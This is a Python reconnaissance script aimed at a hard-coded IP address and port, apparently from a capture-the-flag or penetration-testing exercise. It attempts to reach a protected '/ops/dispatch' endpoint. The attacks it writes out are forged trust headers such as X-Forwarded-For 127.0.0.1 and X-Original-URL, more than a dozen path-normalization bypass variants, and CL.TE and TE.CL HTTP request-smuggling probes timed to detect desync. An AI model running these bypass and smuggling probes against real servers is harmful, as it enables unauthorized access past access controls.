#!/usr/bin/env python3
"""Recon: simple ACL bypass attempts + timing-based smuggling detection."""
import socket, time, sys

HOST, PORT = "89.108.127.99", 14522

def raw(data, timeout=4, read_all=True):
    s = socket.create_connection((HOST, PORT), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(data)
    buf = b""
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            if not read_all and len(buf) > 0:
                break
            buf += chunk
    except socket.timeout:
        pass
    s.close()
    return buf

def req(path, headers=None, method="GET", body=None, host="89.108.127.99:14522"):
    h = {"Host": host}
    if headers:
        h.update(headers)
    head = f"{method} {path} HTTP/1.1\r\n"
    body_bytes = body.encode() if isinstance(body, str) else (body or b"")
    if body is not None and "Content-Length" not in h and "Transfer-Encoding" not in h:
        h["Content-Length"] = str(len(body_bytes))
    for k, v in h.items():
        head += f"{k}: {v}\r\n"
    head += "\r\n"
    return head.encode() + body_bytes

print("=== 1. Header trust bypass ===")
tests = [
    ("XFF local", {"X-Forwarded-For": "127.0.0.1"}),
    ("XFF internal", {"X-Forwarded-For": "10.0.0.1"}),
    ("X-Real-IP", {"X-Real-IP": "127.0.0.1"}),
    ("X-Original-URL", {"X-Original-URL": "/ops/dispatch"}),
    ("X-Rewrite-URL", {"X-Rewrite-URL": "/ops/dispatch"}),
    ("X-Forwarded-Host", {"X-Forwarded-Host": "localhost"}),
    ("internal secret", {"X-Internal-Request": "true"}),
]
for name, hdrs in tests:
    r = raw(req("/ops/dispatch", hdrs))
    first = r.split(b"\r\n")[0].decode(errors="replace") if r else "NO RESPONSE"
    print(f"{name:20s} -> {first}", flush=True)

print("\n=== 2. Path normalization bypass ===")
paths = [
    "/ops/dispatch/",
    "/ops//dispatch",
    "/./ops/dispatch",
    "/ops/../ops/dispatch",
    "/ops/%2e/dispatch",
    "/ops/dispatch%20",
    "/ops/dispatch.",
    "/ops%2fdispatch",
    "/%6f%70%73/dispatch",
    "/ops/./dispatch",
    "/OPS/dispatch",
    "/ops/dispatch#",
    "/api/v1/../ops/dispatch",
    "/static/../ops/dispatch",
]
for p in paths:
    r = raw(req(p))
    first = r.split(b"\r\n")[0].decode(errors="replace") if r else "NO RESPONSE"
    print(f"{p:32s} -> {first}", flush=True)

print("\n=== 3. Timing tests for smuggling ===")
# CL.TE test: backend should wait for chunk terminator -> delay
clte = (
    b"POST / HTTP/1.1\r\n"
    b"Host: 89.108.127.99:14522\r\n"
    b"Content-Length: 4\r\n"
    b"Transfer-Encoding: chunked\r\n"
    b"\r\n"
    b"1\r\n"
    b"Z\r\n"
    b"Q\r\n"   # garbage: if backend uses TE it waits for valid terminator
)
# TE.CL test: body 0-chunk + leftover
tecl = (
    b"POST / HTTP/1.1\r\n"
    b"Host: 89.108.127.99:14522\r\n"
    b"Content-Length: 4\r\n"
    b"Transfer-Encoding: chunked\r\n"
    b"\r\n"
    b"0\r\n"
    b"\r\n"
    b"X"
)

def timed_probe(smuggle_bytes, label):
    t0 = time.time()
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.sendall(smuggle_bytes)
    s.sendall(req("/", headers={"Connection": "keep-alive"}))
    buf = b""
    s.settimeout(15)
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            buf += c
            if buf.count(b"HTTP/1.1") >= 2:
                break
    except socket.timeout:
        pass
    s.close()
    dt = time.time() - t0
    n_resp = buf.count(b"HTTP/1.1")
    print(f"{label}: {dt:.2f}s, responses={n_resp}, len={len(buf)}", flush=True)
    return dt, buf

d0, b0 = timed_probe(req("/") + req("/"), "baseline 2 reqs")
d1, b1 = timed_probe(clte + req("/", headers={"Connection": "keep-alive"}), "CL.TE probe")
d2, b2 = timed_probe(tecl + req("/", headers={"Connection": "keep-alive"}), "TE.CL probe")
if b1:
    print("\nCL.TE probe response tail:\n", b1[-400:].decode(errors="replace"))
if b2:
    print("\nTE.CL probe response tail:\n", b2[-400:].decode(errors="replace"))
